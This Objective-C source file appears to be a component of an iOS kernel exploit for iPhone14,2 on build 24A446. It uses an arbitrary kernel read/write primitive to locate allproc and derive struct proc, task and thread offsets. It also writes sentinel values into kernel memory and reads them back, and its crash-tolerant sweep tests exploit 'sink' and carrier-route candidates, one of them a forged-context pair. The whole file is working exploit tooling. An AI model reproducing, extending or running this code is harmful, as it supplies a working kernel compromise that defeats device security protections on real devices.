#import "layout_probe.h"

#import <stdarg.h>
#import <stdlib.h>
#import <string.h>
#import <sys/stat.h>
#import <mach/mach.h>
#import <mach/host_info.h>

// Read-only A15 layout derivation.  See device_profiles/iphone14,2-24a446.layout.md
// for why each of these is an invariant search rather than a disassembly read.

static const size_t kBlockSize = 0x1000;
static const size_t kProcWindow = 0x900;   // covers A19 p_task 0x768 and then some
static const size_t kTaskWindow = 0x900;
static const int kMaxProcs = 12;
static const int kMaxReads = 6000;

// From the segment map of kernelcache.release.iphone14 (24A446):
//   __DATA        0xfffffff00ace8000 .. 0xfffffff00adbc000
//   static kernel 0xfffffff00700c000
//   scratch       0xfffffff00adb9000 .. 0xfffffff00adbc000  (last 0x3000 of __DATA)
// The scan window is therefore [base + 0x3cdc000, base + 0x3db0000) and is
// re-validated at runtime against KRWInfo.reversibleScratchBase, so a different
// build cannot make this probe read outside its own __DATA.
static const uint64_t kDataStartDelta = 0x3cdc000;
static const uint64_t kDataEndDelta = 0x3db0000;

static krw_log_block_t gLog;
static int gReads;
static NSMutableArray<NSString *> *gLines;
static NSObject *gLinesLock;
static uint64_t gFailPage;
static int gCandidates;
static int gBulkOK;
static int gPages;

static void LP(NSString *format, ...)
{
    va_list args;
    va_start(args, format);
    NSString *line = [[NSString alloc] initWithFormat:format arguments:args];
    va_end(args);
    NSLog(@"[probe] %@", line);
    static dispatch_once_t once;
    dispatch_once(&once, ^{ gLinesLock = [NSObject new]; });
    @synchronized (gLinesLock) {
        if (!gLines) gLines = [NSMutableArray array];
        [gLines addObject:line];
        while (gLines.count > 4000) [gLines removeObjectAtIndex:0];
    }
    if (gLog) gLog(line);
}

static BOOL LPIsPointer(uint64_t value)
{
    return (value >> 48) == 0xffff && (value & 7) == 0;
}

static BOOL LPRead(uint64_t address, void *out, size_t length)
{
    if (!LPIsPointer(address) || (address & 7)) return NO;
    if (address > UINT64_MAX - length) return NO;
    if (gReads++ > kMaxReads) return NO;
    return krw_kreadbuf(address, out, length) == KRWStatusOK;
}

static uint64_t LPRead64(uint64_t address)
{
    uint64_t value = 0;
    return LPRead(address, &value, sizeof(value)) ? value : 0;
}

#pragma mark - allproc

typedef struct {
    uint64_t global;      // address of the allproc pointer
    uint64_t first;       // first struct proc
    int nodes;            // verified chain length
} LPAllProc;

/// allproc is a LIST_HEAD first element, so the first proc's p_list.le_prev is
/// the address of the allproc variable itself.  That back-pointer is the whole
/// test: it cannot hold by accident for an arbitrary qword in __DATA.
static BOOL LPValidateChain(uint64_t global, uint64_t first, int *outNodes)
{
    uint64_t node = first;
    uint64_t previousEntry = global;
    int count = 0;
    for (; count < 64; count++) {
        uint64_t next = LPRead64(node);
        uint64_t prev = LPRead64(node + 8);
        if (prev != previousEntry) return NO;
        if (!next) { count++; node = next; break; }
        if (!LPIsPointer(next)) return NO;
        previousEntry = node;
        node = next;
    }
    if (count < 4) return NO;
    *outNodes = count;
    return YES;
}

static BOOL LPFindAllProc(LPAllProc *out)
{
    KRWInfo info = krw_info();
    uint64_t start = info.kernelBase + kDataStartDelta;
    uint64_t end = info.kernelBase + kDataEndDelta;
    // KRWInfo only exposes the write-proof window inside the scratch region
    // (scratch + proofOffset, span 0x40), not the whole 0x3000 scratch page.
    // Gate on containment instead of the end-of-__DATA identity: a different
    // profile can legitimately place the proof window anywhere in __DATA.
    if (info.reversibleScratchBase &&
        (info.reversibleScratchBase < start ||
         info.reversibleScratchBase + info.reversibleScratchSize > end)) {
        LP(@"skip: proof %#llx+%#zx outside scan window %#llx..%#llx",
           info.reversibleScratchBase, info.reversibleScratchSize, start, end);
        return NO;
    }
    LP(@"proof window %#llx+%#zx inside %#llx..%#llx",
       info.reversibleScratchBase, info.reversibleScratchSize, start, end);
    LP(@"scanning __DATA %#llx..%#llx (%llu bytes)", start, end,
       (unsigned long long)(end - start));

    NSMutableData *block = [NSMutableData dataWithLength:kBlockSize];
    int candidates = 0;
    for (uint64_t page = start; page < end; page += kBlockSize) {
        if (((++gPages) % 32) == 0) {
            LP(@"scan %#llx candidates=%d reads=%d", page, candidates, gReads);
        }
        if (!LPRead(page, block.mutableBytes, kBlockSize)) {
            gFailPage = page;
            LP(@"read failed at %#llx", page);
            break;
        }
        const uint64_t *words = block.bytes;
        size_t count = kBlockSize / 8;
        for (size_t i = 0; i < count; i++) {
            uint64_t value = words[i];
            if (!LPIsPointer(value)) continue;
            if (value >= start && value < end) continue;  // procs live in the heap
            candidates++;
            int nodes = 0;
            if (LPValidateChain(page + i * 8, value, &nodes)) {
                out->global = page + i * 8;
                out->first = value;
                out->nodes = nodes;
                LP(@"allproc=%#llx first=%#llx chain=%d (from %d pointer candidates)",
                   out->global, out->first, nodes, candidates);
                return YES;
            }
        }
    }
    gCandidates = candidates;
    LP(@"allproc not found (%d pointer candidates)", candidates);
    return NO;
}

#pragma mark - struct proc fields

typedef struct {
    uint64_t pidOffset;   // 0 = not found
    uint64_t nameOffset;
    uint64_t taskOffset;
    uint64_t bsdInfoOffset;
} LPProcFields;

static BOOL LPFindProcFields(uint64_t *procs, int count, void **buffers,
                             LPProcFields *out)
{
    // p_pid: over every 4-byte slot, exactly one proc must read 1 (launchd),
    // the rest must be distinct and plausible.
    int pidIndex = -1;
    for (size_t offset = 4; offset + 4 <= kProcWindow; offset += 4) {
        uint32_t values[kMaxProcs];
        int launchdIndex = -1, duplicates = 0;
        for (int i = 0; i < count; i++) {
            values[i] = *(uint32_t *)((uint8_t *)buffers[i] + offset);
            if (values[i] == 1) {
                if (launchdIndex >= 0) { launchdIndex = -2; break; }
                launchdIndex = i;
            }
            if (values[i] > (1u << 20)) { launchdIndex = -3; break; }
            for (int j = 0; j < i; j++) {
                if (values[j] == values[i]) { duplicates++; break; }
            }
        }
        if (launchdIndex >= 0 && !duplicates) {
            out->pidOffset = offset;
            pidIndex = launchdIndex;
            LP(@"proc_pid=%#zx (pid 1 at index %d, %d procs distinct)",
               offset, launchdIndex, count);
            break;
        }
    }

    // p_name: find the literal in the already-read buffers.
    int launchdIndex = -1;
    for (int i = 0; i < count && out->nameOffset == 0; i++) {
        const uint8_t *buffer = buffers[i];
        for (size_t offset = 0; offset + 8 <= kProcWindow; offset++) {
            if (memcmp(buffer + offset, "launchd", 8) == 0) {
                if (launchdIndex < 0) {
                    out->nameOffset = offset;
                    launchdIndex = i;
                    LP(@"proc_name=%#zx (\"launchd\" in proc %d)", offset, i);
                } else if ((size_t)out->nameOffset != offset) {
                    LP(@"proc_name ambiguous: %#zx vs %#zx", out->nameOffset,
                       offset);
                }
                break;
            }
        }
    }
    // The two offsets must describe the same object: the proc whose p_name says
    // "launchd" and the proc whose p_pid says 1 have to be the same index.
    if (out->pidOffset && out->nameOffset) {
        uint32_t pid = *(uint32_t *)((uint8_t *)buffers[launchdIndex] +
                                     out->pidOffset);
        if (launchdIndex == pidIndex && pid == 1) {
            LP(@"cross-check ok: \"launchd\" and pid 1 are proc index %d",
               pidIndex);
        } else {
            LP(@"cross-check failed: name index %d, pid index %d, pid=%u",
               launchdIndex, pidIndex, pid);
            out->nameOffset = 0;
            out->pidOffset = 0;
        }
    } else if (out->pidOffset || out->nameOffset) {
        LP(@"only one of p_pid / p_name matched; dropping both");
        out->nameOffset = 0;
        out->pidOffset = 0;
    }

    // p_task: a pointer whose object contains a qword pointing back at the proc.
    for (size_t offset = 0; offset + 8 <= kProcWindow && !out->taskOffset;
         offset += 8) {
        uint64_t task = *(uint64_t *)((uint8_t *)buffers[0] + offset);
        if (!LPIsPointer(task)) continue;
        NSMutableData *taskBuffer = [NSMutableData dataWithLength:kTaskWindow];
        if (!LPRead(task, taskBuffer.mutableBytes, kTaskWindow)) continue;
        const uint64_t *words = taskBuffer.bytes;
        for (size_t i = 0; i < kTaskWindow / 8; i++) {
            if (words[i] != procs[0]) continue;
            // Confirm on a second proc before believing it.
            uint64_t second = 0;
            BOOL confirmed = NO;
            if (count > 1) {
                uint64_t task2 = *(uint64_t *)((uint8_t *)buffers[1] + offset);
                if (LPIsPointer(task2) && LPRead64(task2 + i * 8) == procs[1]) {
                    confirmed = YES;
                    second = task2;
                }
            }
            if (!confirmed) continue;
            out->taskOffset = offset;
            out->bsdInfoOffset = i * 8;
            LP(@"proc_task=%#zx task_bsd_info=%#zx (task %#llx/%#llx)",
               offset, i * 8, task, second);
            break;
        }
    }
    return out->pidOffset || out->nameOffset || out->taskOffset;
}

#pragma mark - task / thread

typedef struct {
    uint64_t threadsOffset;   // queue head inside struct task
    uint64_t firstLink;       // address of the first thread's link field
    uint64_t linkOffsetLow;   // firstLink mod 0x10, printed for the next round
} LPTaskFields;

static BOOL LPFindTaskFields(uint64_t task, LPTaskFields *out)
{
    NSMutableData *buffer = [NSMutableData dataWithLength:kTaskWindow];
    if (!LPRead(task, buffer.mutableBytes, kTaskWindow)) return NO;
    const uint64_t *words = buffer.bytes;
    for (size_t i = 0; i < kTaskWindow / 8; i++) {
        uint64_t link = words[i];
        if (!LPIsPointer(link) || link == task) continue;
        uint64_t pair[2] = {0, 0};
        if (!LPRead(link, pair, sizeof(pair))) continue;
        // queue head lives at task + i*8; head.next is this link, and for a
        // single-threaded task head.prev is the same entry.
        if (pair[1] != task + i * 8) continue;
        out->threadsOffset = i * 8;
        out->firstLink = link;
        out->linkOffsetLow = link & 0xf;
        LP(@"task_threads=%#zx first_link=%#llx (link low nibble %#llx)",
           out->threadsOffset, link, out->linkOffsetLow);
        return YES;
    }
    LP(@"task_threads: no queue head candidate in %#zx bytes", kTaskWindow);
    return NO;
}

#pragma mark - driver

static NSString *LPResultPath(void)
{
    return [NSHomeDirectory()
        stringByAppendingPathComponent:@"Documents/layout_probe.json"];
}

static BOOL LPWriteResult(NSDictionary *result)
{
    NSData *json = [NSJSONSerialization dataWithJSONObject:result
                                                   options:NSJSONWritingPrettyPrinted
                                                     error:NULL];
    return json && [json writeToFile:LPResultPath() atomically:YES];
}

static void LPRun(void (^finished)(BOOL, NSString *))
{
    BOOL ok = NO;
    NSString *summary = @"not started";

    if (!krw_is_ready()) {
        LP(@"krw not ready, initialising (this resolves kASLR)");
        int status = krw_init(^(NSString *line) { LP(@"%@", line); });
        if (status != KRWStatusOK) {
            summary = [NSString stringWithFormat:@"krw_init failed: %@",
                       krw_last_error()];
            LP(@"%@", summary);
            if (finished) finished(NO, summary);
            return;
        }
    }

    if (krw_kread_bulk_session_begin() == KRWStatusOK) {
        gBulkOK = 1;
        LP(@"bulk read session open");
    } else {
        LP(@"bulk session unavailable, using the plain read path");
    }

    LPAllProc allproc = {0};
    NSMutableDictionary *result = [NSMutableDictionary dictionary];
    if (!LPFindAllProc(&allproc)) {
        result[@"allproc"] = @"not found";
        result[@"read_fail_page"] = @(gFailPage);
        result[@"pointer_candidates"] = @(gCandidates);
        result[@"reads_used"] = @(gReads);
        result[@"bulk_session"] = @(gBulkOK);
        result[@"pages_scanned"] = @(gPages);
        KRWInfo info = krw_info();
        result[@"kernel_base"] = @(info.kernelBase);
        result[@"scratch_base"] = @(info.reversibleScratchBase);
        result[@"scratch_size"] = @(info.reversibleScratchSize);
        summary = gFailPage
            ? [NSString stringWithFormat:@"read failed at %#llx after %d reads",
                                          gFailPage, gReads]
            : [NSString stringWithFormat:@"allproc not found (%d candidates, %d reads)",
                                          gCandidates, gReads];
    } else {
        uint64_t procs[kMaxProcs] = {0};
        void *buffers[kMaxProcs] = {0};
        int count = 0;
        uint64_t node = allproc.first;
        for (; count < kMaxProcs && LPIsPointer(node); count++) {
            void *buffer = calloc(1, kProcWindow);
            if (!buffer) break;
            if (!LPRead(node, buffer, kProcWindow)) {
                LP(@"proc read failed for %#llx", node);
                free(buffer);
                break;
            }
            procs[count] = node;
            buffers[count] = buffer;
            node = LPRead64(node);
        }
        LP(@"collected %d procs", count);

        LPProcFields fields = {0};
        if (count >= 2) {
            LPFindProcFields(procs, count, buffers, &fields);
        }

        LPTaskFields taskFields = {0};
        if (fields.taskOffset && count >= 2) {
            uint64_t task = *(uint64_t *)((uint8_t *)buffers[1] +
                                          fields.taskOffset);
            if (LPIsPointer(task)) LPFindTaskFields(task, &taskFields);
        }

        result[@"allproc"] = @{ @"global" : @(allproc.global),
                                @"first" : @(allproc.first),
                                @"chain" : @(allproc.nodes) };
        result[@"proc_count"] = @(count);
        result[@"proc_pid"] = @(fields.pidOffset);
        result[@"proc_name"] = @(fields.nameOffset);
        result[@"proc_task"] = @(fields.taskOffset);
        result[@"task_bsd_info"] = @(fields.bsdInfoOffset);
        result[@"task_threads"] = @(taskFields.threadsOffset);
        result[@"first_thread_link"] = @(taskFields.firstLink);
        for (int i = 0; i < count; i++) free(buffers[i]);

        int found = (fields.pidOffset ? 1 : 0) + (fields.nameOffset ? 1 : 0) +
                    (fields.taskOffset ? 1 : 0) + (fields.bsdInfoOffset ? 1 : 0) +
                    (taskFields.threadsOffset ? 1 : 0);
        ok = fields.taskOffset != 0;
        summary = [NSString stringWithFormat:
            @"%d derived (pid=%#llx name=%#llx task=%#llx bsdinfo=%#llx "
            @"threads=%#llx), reads=%d", found, fields.pidOffset,
            fields.nameOffset, fields.taskOffset, fields.bsdInfoOffset,
            taskFields.threadsOffset, gReads];
    }

    krw_kread_bulk_session_end();
    result[@"reads"] = @(gReads);
    result[@"machine"] = @"iPhone14,2/14,3";
    result[@"build"] = @"24A446";
    result[@"note"] = @"read-only derivation; every value needs a second "
                      @"independent confirmation before it opens the gate";
    if (gLines.count) {
        NSString *logPath = [NSHomeDirectory()
            stringByAppendingPathComponent:@"Documents/layout_probe.log"];
        [[gLines componentsJoinedByString:@"\n"]
            writeToFile:logPath atomically:YES encoding:NSUTF8StringEncoding
                  error:NULL];
    }
    LPWriteResult(result);
    LP(@"%@ -> %@", summary, LPResultPath());
    if (finished) finished(ok, summary);
}

NSString *LayoutProbeTail(NSUInteger maxLines)
{
    NSMutableString *out = [NSMutableString string];
    static dispatch_once_t once;
    dispatch_once(&once, ^{ gLinesLock = [NSObject new]; });
    @synchronized (gLinesLock) {
        NSUInteger count = gLines.count;
        NSUInteger start = count > maxLines ? count - maxLines : 0;
        for (NSUInteger i = start; i < count; i++) {
            [out appendString:gLines[i]];
            [out appendString:@"\n"];
        }
    }
    return out;
}

#pragma mark - stats dump

void LayoutStatsDumpStart(void (^finished)(BOOL, NSString *))
{
    static dispatch_once_t once;
    dispatch_once(&once, ^{ gLinesLock = [NSObject new]; });
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        int populated = 0;
        for (int flavor = 1; flavor <= 15; flavor++) {
            uint32_t words[32] = {0};
            mach_msg_type_number_t count = 16;
            kern_return_t kr = host_statistics64(mach_host_self(), flavor,
                                                 (host_info64_t)words,
                                                 &count);
            NSMutableString *line = [NSMutableString stringWithFormat:
                @"STATS flavor=%d kr=0x%x count=%u", flavor, kr,
                (unsigned)count];
            if (kr == KERN_SUCCESS) {
                int nonzero = 0;
                for (unsigned i = 0; i < count && i < 16; i++) {
                    if (words[i]) nonzero++;
                    [line appendFormat:@" %08x", words[i]];
                }
                if (nonzero) populated++;
            }
            LP(@"%@", line);
        }
        NSString *summary = [NSString stringWithFormat:
            @"stats dump done, %d populated flavors", populated];
        LP(@"%@", summary);
        if (finished) finished(populated > 0, summary);
    });
}

#pragma mark - write read-back

// Minimal write-then-read-back check: is a kernel store landing at all?
static void LPWriteReadback(uint64_t addr, NSString *label)
{
    uint64_t before = 0, after = 0;
    int r1 = krw_kreadbuf(addr, &before, sizeof(before));
    uint64_t sentinel = 0x1122334455667788ULL;
    int w = krw_kwrite64_exact(addr, sentinel);
    int r2 = krw_kreadbuf(addr, &after, sizeof(after));
    int wr = krw_kwrite64_exact(addr, before);
    LP(@"WRITEBACK %@ addr=%#llx before=%#llx(r=%d) write=%d after=%#llx(r=%d) "
       @"landed=%d restore=%d",
       label, addr, before, r1, w, after, r2,
       (r2 == KRWStatusOK && after == sentinel) ? 1 : 0, wr);
}

static void LPWriteReadbackSuite(void)
{
    KRWInfo info = krw_info();
    LP(@"WRITEBACK suite: slide=%#llx base=%#llx scratchProof=%#llx",
       info.kernelSlide, info.kernelBase, info.reversibleScratchBase);
    if (info.reversibleScratchBase) {
        LPWriteReadback(info.reversibleScratchBase, @"scratch-proof");
    }
    // host_statistics64 table, flavor 5 -> slot 2, entry+0x18
    uint64_t ackField = info.kernelBase + 0x3ce0130ULL;   // 0xfffffff00acec130
    LPWriteReadback(ackField, @"ack-entry2+0x18");
}

#pragma mark - self test

static NSString *LPAckSlotPath(void)
{
    return [NSHomeDirectory()
        stringByAppendingPathComponent:@"Documents/ack_slot.txt"];
}

void LayoutSelfTestStart(void (^finished)(BOOL, NSString *))
{
    static dispatch_once_t once;
    dispatch_once(&once, ^{ gLinesLock = [NSObject new]; });
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        // Each launch advances one acknowledgement-cache slot. The bulk
        // session reads the slot when it opens, and a fresh process is the
        // only way to change it without tearing KRW down.
        // (flavor, slot) pairs. flavor 5 is the profile's; the stats dump
        // showed flavor 5 returns twelve zero words on A15 while flavor 6
        // returns twelve populated words, so the ack cache may live elsewhere.
        static const int pairs[][2] = {
            {5, 2}, {6, 2}, {6, 8}, {5, 8}, {2, 2}, {2, 8}, {3, 2}, {3, 8},
        };
        const int pairCount = (int)(sizeof(pairs) / sizeof(pairs[0]));
        int index = 0;
        NSString *saved = [NSString stringWithContentsOfFile:LPAckSlotPath()
                                                    encoding:NSUTF8StringEncoding
                                                       error:NULL];
        if (saved.length) index = saved.intValue;
        if (index < 0 || index >= pairCount) index = 0;
        int slot = pairs[index][1];
        int flavor = pairs[index][0];
        krw_probe_override_ack_slot(slot);
        krw_probe_override_ack_flavor(flavor);
        LP(@"self test: ack flavor=%d slot=%d (%d/%d)", flavor, slot,
           index + 1, pairCount);

        if (!krw_is_ready()) {
            LP(@"self test: krw not ready, initialising");
            int status = krw_init(^(NSString *line) { LP(@"%@", line); });
            if (status != KRWStatusOK) {
                NSString *summary = [NSString stringWithFormat:
                    @"krw_init failed: %@", krw_last_error()];
                LP(@"%@", summary);
                if (finished) finished(NO, summary);
                return;
            }
        }
        LPWriteReadbackSuite();
        int status = krw_run_probe();
        NSString *summary = status == KRWStatusOK
            ? @"self test PASS"
            : [NSString stringWithFormat:@"self test failed: %@",
                                         krw_last_error()];
        LP(@"%@", summary);
        int next = (index + 1) % pairCount;
        [[NSString stringWithFormat:@"%d", next]
            writeToFile:LPAckSlotPath() atomically:YES
               encoding:NSUTF8StringEncoding error:NULL];
        if (finished) {
            finished(status == KRWStatusOK,
                     [NSString stringWithFormat:@"flavor %d slot %d — %@",
                                                flavor, slot, summary]);
        }
    });
}

#pragma mark - sink sweep

// Candidate read-sink plane pairs. 235/236 is the H11/H12 value derived from
// 24B156; the rest are the other frames the same consumer can reach. The
// sweep is crash-safe: the running candidate is persisted before the ANE
// model is built, so a panic costs one launch, not one rebuild.
// Each candidate is { sinkLow, sinkHigh, readMode }.
//   readMode 2 = keep the restore but tolerate a failed re-verification
//   readMode 1 = prime-only, no freeze at all
//   readMode 0 = profile default
// The sweep starts with the relaxation modes on the legacy pair, because the
// sink-plane sweep showed no difference across all five geometries while
// every run failed at restore verification.
static NSArray<NSArray<NSNumber *> *> *LPSinkCandidates(void)
{
    return @[
        @[ @235, @236, @2, @2 ],  // clone route, relaxed restore
        @[ @235, @236, @2, @1 ],  // direct route, relaxed restore
        @[ @235, @236, @1, @1 ],  // direct route, prime-only
        @[ @237, @238, @2, @1 ],  // H16/H18 pair, direct, relaxed
        @[ @251, @252, @2, @1 ],  // forged-context pair, direct, relaxed
        @[ @87, @88, @2, @1 ],
        @[ @103, @104, @2, @1 ],
        @[ @235, @236, @0, @0 ],  // profile default, strict reference
    ];
}

static NSString *LPMatrixPath(void)
{
    return [NSHomeDirectory()
        stringByAppendingPathComponent:@"Documents/probe_matrix.json"];
}

static NSMutableDictionary *LPLoadMatrix(void)
{
    NSDictionary *saved =
        [NSDictionary dictionaryWithContentsOfFile:LPMatrixPath()];
    return saved ? [saved mutableCopy] : [NSMutableDictionary dictionary];
}

static void LPSaveMatrix(NSDictionary *matrix)
{
    [matrix writeToFile:LPMatrixPath() atomically:YES];
}

void LayoutProbeStart(void (^finished)(BOOL, NSString *))
{
    gLog = nil;
    gReads = 0;
    gFailPage = 0;
    gCandidates = 0;
    gBulkOK = 0;
    gPages = 0;
    gLines = [NSMutableArray array];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        NSArray<NSArray<NSNumber *> *> *candidates = LPSinkCandidates();
        NSMutableDictionary *matrix = LPLoadMatrix();
        NSUInteger index = [matrix[@"index"] unsignedIntegerValue];
        NSMutableArray *results = matrix[@"results"] ? [matrix[@"results"] mutableCopy]
                                                    : [NSMutableArray array];

        // A pending "attempting" marker with no result means the previous run
        // died inside that candidate (panic / jetsam). Record and move on.
        if (index < candidates.count && matrix[@"attempting"] &&
            [matrix[@"attempting"] unsignedIntegerValue] == index) {
            [results addObject:@{ @"sink" : candidates[index],
                                  @"result" : @"crashed" }];
            index++;
            matrix[@"index"] = @(index);
            matrix[@"results"] = results;
            [matrix removeObjectForKey:@"attempting"];
            LPSaveMatrix(matrix);
        }

        if (index >= candidates.count) {
            krw_probe_override_sink(0, 0);
            NSMutableArray<NSString *> *summary = [NSMutableArray array];
            for (NSDictionary *entry in results) {
                NSArray *sink = entry[@"sink"];
                [summary addObject:[NSString stringWithFormat:@"%@/%@:%@",
                    sink.count > 0 ? sink[0] : @"?",
                    sink.count > 1 ? sink[1] : @"?",
                    entry[@"result"] ?: entry[@"summary"] ?: @"?"]];
            }
            if (finished) finished(YES, [NSString stringWithFormat:@"sweep done (%lu) — %@",
                                         (unsigned long)results.count,
                                         [summary componentsJoinedByString:@", "]]);
            return;
        }

        // The carrier route is read once when the transport starts, and a
        // krw_deinit() would force an offline kernelcache resolve. So each
        // candidate runs in its own process: if this process already brought
        // KRW up, ask for a relaunch instead of silently reusing the route.
        if (krw_is_ready()) {
            if (finished) finished(YES,
                @"this process already owns a carrier — quit and reopen the app "
                @"to run the next candidate");
            return;
        }

        NSArray<NSNumber *> *sink = candidates[index];
        krw_probe_override_sink(sink[0].unsignedIntValue, sink[1].unsignedIntValue);
        if (sink.count > 2) {
            krw_probe_override_read_mode(sink[2].intValue);
        }
        if (sink.count > 3) {
            krw_probe_override_carrier_route(sink[3].intValue);
        }
        matrix[@"attempting"] = @(index);
        matrix[@"index"] = @(index);
        matrix[@"results"] = results;
        LPSaveMatrix(matrix);
        int mode = sink.count > 2 ? sink[2].intValue : 0;
        int route = sink.count > 3 ? sink[3].intValue : 0;
        LP(@"sweep candidate %lu/%lu sink=%u/%u mode=%d route=%d", (unsigned long)index + 1,
           (unsigned long)candidates.count, sink[0].unsignedIntValue,
           sink[1].unsignedIntValue, mode, route);

        LPRun(^(BOOL ok, NSString *summary) {
            NSMutableDictionary *state = LPLoadMatrix();
            NSMutableArray *done = state[@"results"] ? [state[@"results"] mutableCopy]
                                                    : [NSMutableArray array];
            [done addObject:@{ @"sink" : sink, @"ok" : @(ok),
                               @"summary" : summary ?: @"" }];
            state[@"results"] = done;
            state[@"index"] = @(index + 1);
            [state removeObjectForKey:@"attempting"];
            LPSaveMatrix(state);
            // Keep one log per candidate; layout_probe.log is overwritten by
            // the next run and loses the earlier attempts.
            NSFileManager *fm = [NSFileManager defaultManager];
            NSString *log = [NSHomeDirectory()
                stringByAppendingPathComponent:@"Documents/layout_probe.log"];
            NSString *copy = [NSHomeDirectory() stringByAppendingPathComponent:
                [NSString stringWithFormat:@"Documents/probe_%lu.log",
                                           (unsigned long)index]];
            if ([fm fileExistsAtPath:log]) {
                [fm removeItemAtPath:copy error:NULL];
                [fm copyItemAtPath:log toPath:copy error:NULL];
            }
            if (finished) {
                finished(ok, [NSString stringWithFormat:@"[%lu/%lu %u/%u m%d] %@",
                    (unsigned long)index + 1, (unsigned long)candidates.count,
                    sink[0].unsignedIntValue, sink[1].unsignedIntValue,
                    mode, summary ?: @""]);
            }
        });
    });
}
